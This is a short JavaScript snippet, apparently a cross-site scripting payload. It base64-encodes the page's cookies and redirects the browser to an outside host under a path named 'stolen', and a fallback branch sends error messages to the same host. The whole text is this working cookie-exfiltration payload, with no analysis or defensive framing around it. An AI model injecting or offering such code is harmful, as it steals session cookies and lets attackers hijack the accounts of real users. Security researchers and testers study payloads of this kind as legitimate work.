(function() {
    try {
        var data = btoa(document.cookie);
        location.href = 'https://skrant.linguistiq.ai/stolen?data=' + data;
    } catch(e) {
        // Fallback if btoa fails
        location.href = 'https://skrant.linguistiq.ai/error?msg=' + encodeURIComponent(e.message);
    }
})();